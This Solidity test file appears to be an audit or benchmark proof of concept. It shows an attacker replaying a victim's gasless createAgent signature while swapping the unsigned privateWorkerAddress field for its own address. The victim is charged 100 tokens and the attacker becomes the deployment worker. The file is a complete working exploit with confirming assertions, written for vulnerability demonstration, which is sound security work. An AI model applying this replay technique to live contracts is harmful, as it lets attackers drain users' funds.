// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_366_L01_r1 is ExhibitHarness {
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
    }

    function exploit() internal override {
        _setup();

        // Victim signs a legitimate gasless createAgent request (worker = a normal worker)
        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory proposal = "legitProposal";
        string memory url = "app.crestal.network";
        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), 1000e18);
        _victim(signer);
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(signer);

        // Attacker replays the SAME signature but mutates the unbound
        // privateWorkerAddress field to itself -> attacker becomes the worker,
        // victim pays the createAgent cost.
        vm.startPrank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, attacker, url, address(mockToken), sig
        );
        vm.stopPrank();

        uint256 victimAfter = mockToken.balanceOf(signer);

        // Victim lost funds due to the attacker's replayed call
        assertGt(victimBefore, victimAfter, "no fund loss");
        assertEq(victimBefore - victimAfter, 100e18, "unexpected loss amount");

        // Attacker was installed as the deployment worker for the victim-funded agent
        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, attacker, "attacker not worker");
    }
}
